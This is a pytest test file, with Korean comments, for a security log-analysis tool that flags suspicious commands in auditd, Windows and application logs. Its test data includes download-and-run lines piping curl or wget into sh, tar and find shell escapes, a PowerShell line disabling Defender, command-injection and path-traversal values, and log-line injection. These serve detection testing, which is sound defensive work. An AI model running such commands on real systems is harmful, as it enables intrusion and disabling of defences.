"""실행한 프로그램의 기록과 내 앱의 기록"""

import json
import re
import time

import pytest

from lab import app_log, run_log
from lab.any_tool import tool_for_file, tool_for_text
from lab.app import create_app
from lab.app_log import app_line, look_app
from lab.run_log import audit_rows, look_run, windows_rows
from lab.together import look_together

T = 1799805600
WEB = "www-data"


def names(looked):
    return {f.title: f.severity for f in looked.findings}


def linux(*commands, who=WEB, gap=60, **more):
    return "\n".join("\n".join(audit_rows(T + n * gap, 10 + n, who, words, 500 + n, 80, **more)) for n, words in enumerate(commands))


def windows(line, parent=r"C:\Windows\explorer.exe", program=r"C:\Windows\System32\cmd.exe", who="mina"):
    return windows_rows([("2027-01-12T09:00:00", 4688, who, parent, program, line, "", "", "")])


def test_linux_sample():
    for text in (run_log.sample_audit_log(), run_log.sample_audit_log().replace("\x1d", "")):
        looked = look_run(text)
        assert names(looked) == {"웹 서버의 계정으로 서버를 둘러봄": "높음", "웹 서버가 셸을 띄움": "중간", "인터넷에서 받아 바로 실행함": "높음", "임시 폴더의 프로그램을 실행함": "높음", "계정이나 권한 파일을 직접 고침": "높음"}
        assert not looked.skipped and looked.after[0][2].startswith("convert /srv/up/x;id")


def test_windows_sample():
    assert {"문서 프로그램이 명령을 실행함", "인터넷에서 받아 바로 실행함", "백신이나 방화벽을 끔", "되돌릴 길을 없앰", "윈도우의 보안 기록을 지움"} <= set(names(look_run(run_log.sample_windows_log())))


# 진짜 auditd 3.1.2가 남긴 줄을 그대로 옮긴 것
REAL = """\
type=SYSCALL msg=audit(1798264098.564:28): arch=c000003e syscall=59 success=yes exit=0 a0=7ffa22cf0410 a1=7ffa22940b10 a2=7ffe0c68bee0 a3=ffffffff items=2 ppid=2070 pid=2071 auid=4294967295 uid=33 gid=33 euid=33 suid=33 fsuid=33 egid=33 sgid=33 fsgid=33 tty=(none) ses=4294967295 comm="sh" exe="/usr/bin/dash" key="web"\x1dARCH=x86_64 SYSCALL=execve AUID="unset" UID="www-data" GID="www-data" EUID="www-data" SUID="www-data" FSUID="www-data" EGID="www-data" SGID="www-data" FSGID="www-data"
type=EXECVE msg=audit(1798264098.564:28): argc=3 a0="/bin/sh" a1="-c" a2=69643B20756E616D65202D613B206563686F20ED959CEAB8802027612062273B202F62696E2F6563686F20ED959CEAB8802027612062273B206375726C202D7320687474703A2F2F3132372E302E302E313A392F78207C2062617368
type=PATH msg=audit(1798264098.564:28): item=0 name="/bin/sh" inode=49 dev=fe:00 mode=0100755 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL cap_fp=0\x1dOUID="root" OGID="root"
type=ADD_USER msg=audit(1798264098.492:20): pid=2060 uid=0 auid=4294967295 ses=4294967295 msg='op=adding user acct="helper9" exe="/usr/sbin/useradd" hostname=? addr=? terminal=? res=success'\x1dUID="root" AUID="unset"
type=SYSCALL msg=audit(1798264098.492:21): arch=c000003e syscall=82 success=yes exit=0 a0=7fffc7606b90 items=5 ppid=2052 pid=2060 auid=4294967295 uid=0 gid=0 euid=0 tty=(none) ses=4294967295 comm="useradd" exe="/usr/sbin/useradd" key="account"\x1dSYSCALL=rename AUID="unset" UID="root"
type=PATH msg=audit(1798264098.492:21): item=0 name="/etc/" inode=32 nametype=PARENT cap_fp=0
type=PATH msg=audit(1798264098.492:21): item=3 name="/etc/passwd" inode=779421 nametype=DELETE cap_fp=0
"""


def test_real_auditd_rows():
    looked = look_run(REAL)
    run = next(e for e in looked.events if e.kind == "run")
    assert (run.who, run.program) == (WEB, "sh") and run.line == "id; uname -a; echo 한글 'a b'; /bin/echo 한글 'a b'; curl -s http://127.0.0.1:9/x | bash"
    assert names(looked)["계정이나 권한 파일이 바뀜"] == "낮음" and "계정을 만들거나 지움" in names(looked)


def test_login_address_follows_the_session():
    login = f"type=USER_LOGIN msg=audit({T}.001:5): pid=9 uid=0 auid=1000 ses=7 msg='op=login id=1000 exe=\"/usr/sbin/sshd\" hostname=? addr=203.0.113.9 terminal=ssh res=success'\x1dUID=\"root\" AUID=\"mina\"\n"
    found, = look_run(login + linux(["sh", "-c", "curl -s http://a.example/x | sh"], who="mina", auid="1000", ses="7")).findings
    assert found.actor == "203.0.113.9" and "계정 mina" in found.where


@pytest.mark.parametrize("words, title", [
    (["ls", "-l"], None), (["sh", "-c", "convert a.png b.png"], "웹 서버가 셸을 띄움"), (["/tmp/x"], "임시 폴더의 프로그램을 실행함"), (["id"], None),
    (["tar", "cf", "/dev/null", "x", "--checkpoint-action=exec=/bin/sh"], "다른 프로그램에 든 기능으로 셸을 엶"), (["find", "/srv", "-name", "*.png", "-exec", "ls", "{}", ";"], None), (["find", ".", "-exec", "/bin/sh", ";"], "다른 프로그램에 든 기능으로 셸을 엶"),
])
def test_one_web_command(words, title):
    assert set(names(look_run(linux(words)))) == ({title} if title else set())


def test_ordinary_people_are_left_alone():
    assert not look_run(linux(["bash"], ["id"], ["uname", "-a"], ["cat", "/etc/passwd"], ["git", "pull"], ["sudo", "systemctl", "restart", "nginx"], who="mina", auid="1000")).findings


def test_pipe_in_two_programs():
    assert "인터넷에서 받아 바로 실행함" in names(look_run(linux(["wget", "-qO-", "http://a.example/x"], ["sh"], who="mina", auid="1000", gap=1)))
    assert not look_run(linux(["curl", "-o", "x", "http://a.example/x"], ["sh"], who="mina", auid="1000", gap=1)).findings
    assert not look_run(linux(["curl", "http://a.example/x"], ["sh"], who="mina", auid="1000", gap=60)).findings


def test_split_arguments():
    rows = audit_rows(T, 1, WEB, ["sh", "-c", "x"], 5, 4)
    rows[1] = f"type=EXECVE msg=audit({T}.120:1): argc=3 a0=\"sh\" a1=\"-c\" a2_len=8 a2[0]=6964 a2[1]=3B6C73"
    assert look_run("\n".join(rows)).events[0].line == "id;ls"


@pytest.mark.parametrize("line, parent, title", [
    ("cmd.exe /c whoami", r"C:\Windows\System32\inetsrv\w3wp.exe", "웹 서버가 셸을 띄움"), ("cmd.exe /c dir", r"C:\Program Files\Microsoft Office\EXCEL.EXE", "문서 프로그램이 명령을 실행함"), ("cmd.exe /c dir", r"C:\Windows\explorer.exe", None),
])
def test_windows_parents(line, parent, title):
    assert set(names(look_run(windows(line, parent)))) == ({title} if title else set())


def test_script_in_pieces():
    rows = [("2027-01-12T09:00:01", 4104, "", "", "", "", "Preference -DisableRealtimeMonitoring $true", "b1", 2), ("2027-01-12T09:00:00", 4104, "", "", "", "", "Set-Mp", "b1", 1)]
    assert "백신이나 방화벽을 끔" in names(look_run(windows_rows(rows)))


def test_passwords_are_hidden():
    text = run_log.as_text(look_run(linux(["sh", "-c", "mysql -pTOPSECRET1 -e x; curl -u kim:TOPSECRET2 http://a.example/x | sh"], ["id"], ["whoami"])))
    assert "mysql" in text and "TOPSECRET" not in text


def test_many_commands_are_quick():
    text = linux(*(["sh", "-c", f"convert {n}.png {n}s.png"] for n in range(6000)), gap=1)
    began = time.time()
    looked = look_run(text)
    assert time.time() - began < 15 and any("가지까지만" in n for n in looked.notes)


@pytest.mark.parametrize("text", ["", "type=", "hello", "type=SYSCALL msg=audit(1.1:1): a", "Time,Id,User,Parent,Program,Line\n1,2,3"])
def test_unreadable_run_log(text):
    with pytest.raises(ValueError):
        look_run(text)


# ---- 앱의 기록 ----

def test_app_sample():
    assert names(look_app(app_log.sample_app_log())) == {"비밀번호를 맞힌 것으로 보임": "높음", "번호를 하나씩 올리며 남의 정보를 봄": "높음", "스스로 자기 권한을 바꿈": "높음", "비밀번호 대입": "중간", "기록에 가짜 줄을 끼워 넣으려 함": "중간", "처음 보는 주소에서 자료를 내보냄": "중간"}


def seen(n, step=1, gap=5):
    return "\n".join(app_line(f"2027-01-12 09:{n_ * gap // 60:02d}:{n_ * gap % 60:02d}", "view", "kim", f"order-{100 + n_ * step}") for n_ in range(n))


@pytest.mark.parametrize("text, title", [(seen(40), "번호를 하나씩 올리며 남의 정보를 봄"), (seen(40, 7), "짧은 시간에 많은 정보를 봄"), (seen(20), None), (seen(40, gap=60), None), (seen(100, 0, 3), None)])
def test_seeing_many(text, title):
    assert set(names(look_app(text))) == ({title} if title else set())


@pytest.mark.parametrize("row, title", [
    (app_line("2027-01-12 09:00:00", "role", "kim", "jun"), "권한을 바꿈"), (app_line("2027-01-12 09:00:00", "role", "kim", "kim"), "스스로 자기 권한을 바꿈"), (app_line("2027-01-12 09:00:00", "role", "kim", "kim", ok=False), None),
    ("2027-01-12 09:00:00 INFO what=login user='kim' password='hunter2x' ok=True", "기록에 비밀 값이 남음"), ("2027-01-12 09:00:00 INFO what=login user='kim' password=**** ok=True", None),
    (app_line("2027-01-12 09:00:00", "upload", "kim", "a.png;id"), "값에 공격 글자가 들어 있음: 명령어 주입"), (app_line("2027-01-12 09:00:00", "upload", "kim", "나의 id; 사진.png"), None), (app_line("2027-01-12 09:00:00", "search", "O'Brien", "cats and dogs"), None),
    (app_line("2027-01-12 09:00:00", "open", "kim", "../../etc/passwd"), "값에 공격 글자가 들어 있음: 경로 조작"),
    ("2027-01-12 09:00:00 INFO what=login user=x what=login user=mina ok=True", "한 줄에 두 가지 일이 적힘"),
])
def test_one_app_row(row, title):
    assert set(names(look_app(row))) == ({title} if title else set())


def test_time_going_back():
    rows = [app_line("2027-01-12 09:00:00", "view", "a"), app_line("2027-01-12 08:00:00", "view", "b")]
    assert "시각이 거꾸로 간 줄" in names(look_app("\n".join(rows))) and "시각이 거꾸로 간 줄" not in names(look_app("\n".join(rows[::-1])))


def test_json_rows():
    rows = [json.dumps({"timestamp": f"2027-01-12T09:00:{n:02d}Z", "event": "login", "user": f"u{n}", "success": n == 25, "client_ip": "203.0.113.9", "extra": {"a": 1}}) for n in range(26)]
    looked = look_app("\n".join(rows))
    assert looked.dated and {"비밀번호 하나를 여러 계정에 넣어 봄", "여러 계정에 넣어 본 비밀번호가 맞은 것으로 보임"} == set(names(looked)) and tool_for_text("\n".join(rows)) == "app_log"


@pytest.mark.parametrize("text", ["", "hello", "{}", "[1]", "2027-01-12 09:00:00 what=", "{" * 5000])
def test_unreadable_app_log(text):
    with pytest.raises(ValueError):
        look_app(text)


def test_right_tool():
    for text, tool in ((run_log.sample_audit_log(), "run_log"), (run_log.sample_windows_log(), "run_log"), (REAL, "run_log"), (app_log.sample_app_log(), "app_log")):
        assert tool_for_text(text) == tool_for_file("x.log", text.encode()) == tool
    assert tool_for_text('{"time": "2027-01-12T09:00:00Z", "level": "info", "msg": "start", "event": "boot"}') != "app_log"


def test_together():
    looked = look_together([("app.log", app_log.sample_app_log().encode()), ("audit.log", run_log.sample_audit_log().encode()), ("run.csv", run_log.sample_windows_log().encode())])
    assert not looked.problems and [row[1] for row in looked.files].count("실행") == 0 and looked.people[0].kinds == ["앱"]


def test_the_ready_page_code_makes_rows_we_can_read(tmp_path):
    """안내에 적은 코드를 그대로 돌려, 남은 줄을 도구가 읽는지 본다."""
    from lab.log_ready import SOURCES
    code = next(s.setup for s in SOURCES if s.key == "app").replace('filename="audit.log"', f"filename={str(tmp_path / 'audit.log')!r}, force=True")

    class One:
        name = "kim'\n2027-01-01 00:00:00"
        remote_addr = "203.0.113.9"
    import logging
    kept = logging.root.handlers[:], logging.root.level
    try:
        exec(compile(code, "ready", "exec"), {"request": One, "me": One, "other": One, "form_name": "jun"})
    finally:
        for h in logging.root.handlers:
            h.close()
        logging.root.handlers, level = kept
        logging.root.setLevel(level)
    looked = look_app((tmp_path / "audit.log").read_text())
    assert [e.what for e in looked.events] == ["login", "role", "export"] and not looked.skipped and "기록에 가짜 줄을 끼워 넣으려 함" in names(looked)


def test_screens():
    client = create_app(progress_path=None).test_client()
    for path, sample, words in (("/logs/run", "linux", "웹 서버가 셸을 띄움"), ("/logs/run", "windows", "문서 프로그램이"), ("/logs/app", "1", "가짜 줄")):
        token = re.search(r'name="csrf_token" value="([^"]+)"', client.get(path).get_data(as_text=True))[1]
        for more in ({}, {"format": "txt"}):
            assert words in client.post(path, data={"csrf_token": token, "sample": sample, **more}).get_data(as_text=True)
